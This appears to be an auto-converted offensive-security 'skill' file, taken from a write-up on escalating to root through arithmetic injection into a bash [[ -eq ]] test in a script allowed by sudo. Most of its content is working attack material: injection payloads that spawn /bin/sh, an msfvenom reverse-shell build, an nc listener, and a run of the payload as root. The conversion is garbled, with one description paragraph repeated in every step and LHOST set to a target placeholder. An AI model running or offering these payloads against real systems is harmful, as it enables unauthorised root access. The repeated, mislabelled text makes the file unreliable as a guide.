---
id: challenge-bash-eq-privilege-escalation-f21b01
name: bash eq privilege escalation
description: Please see this post for details. If we can execute above command as root, and the /opt/example.sh contains the numeric comparison such as [[ $var -eq 42 ]], we can execute arbitrary command. To execute arbitrary command, answer this question as below. inject arbitrary command before the correct number (42).
category: pwn
triggers: [bash eq privilege escalation, general, unknown, bash, privilege, escalation]
tools: [netcat]
artifacts: [.elf]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-629880eb7d7f
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# bash eq privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-629880eb7d7f.json` (`TECH-B0826582DD3AC755`)
**Source validation:** `imported`

## When to use

- bash eq privilege escalation
- general
- Unknown

## Steps

### 1. Investigation

Please see this post for details. If we can execute above command as root, and the /opt/example.sh contains the numeric comparison such as [[ $var -eq 42 ]], we can execute arbitrary command. To execute arbitrary command, answer this question as below. inject arbitrary command before the correct number (42).

```bash
sudo -l

(root) /bin/bash /opt/example.sh
```

### 2. Investigation (command 2)

Please see this post for details. If we can execute above command as root, and the /opt/example.sh contains the numeric comparison such as [[ $var -eq 42 ]], we can execute arbitrary command. To execute arbitrary command, answer this question as below. inject arbitrary command before the correct number (42).

```bash
#!/bin/bash

read -rp "Enter guess: " num

if [[ $num -eq 42 ]]
then
  echo "Correct"
else
  echo "Wrong"
fi
```

### 3. Investigation (command 3)

Please see this post for details. If we can execute above command as root, and the /opt/example.sh contains the numeric comparison such as [[ $var -eq 42 ]], we can execute arbitrary command. To execute arbitrary command, answer this question as below. inject arbitrary command before the correct number (42).

```bash
sudo /bin/bash /opt/example.sh
Enter guess: a[$(date >&2)]+42
Sun Feb  4 19:06:19 PST 2018
Correct
```

### 4. Exploitation (Get a Shell Directly)

It’s easy if we can execute the bash script as root. We only need to insert /bin/sh or /bin/bash command in the answer.

```bash
sudo /bin/bash /opt/example.sh
Enter guess: a[$(/bin/sh >&2)]+42
$
```

### 5. Exploitation (Get a Shell Indirectly)

We can also inject a bash script and execute arbitrary code. First, create a reverse shell script /tmp/shell.elf using msfvenom. Then start a listener in local machine. Now execute the bash script as root. We should get a root shell in local terminal.

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST={target_ip} LPORT=4444 -f elf -o /tmp/shell.elf
chmod +x /tmp/shell.elf
```

### 6. Exploitation (Get a Shell Indirectly) (command 2)

We can also inject a bash script and execute arbitrary code. First, create a reverse shell script /tmp/shell.elf using msfvenom. Then start a listener in local machine. Now execute the bash script as root. We should get a root shell in local terminal.

```bash
nc -lvnp 4444
```

### 7. Exploitation (Get a Shell Indirectly) (command 3)

We can also inject a bash script and execute arbitrary code. First, create a reverse shell script /tmp/shell.elf using msfvenom. Then start a listener in local machine. Now execute the bash script as root. We should get a root shell in local terminal.

```bash
sudo /bin/bash /opt/example.sh
Enter guess: a[$(/tmp/shell.elf)]+42
```

## Placeholders to review

`PST`, `LHOST`, `LPORT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
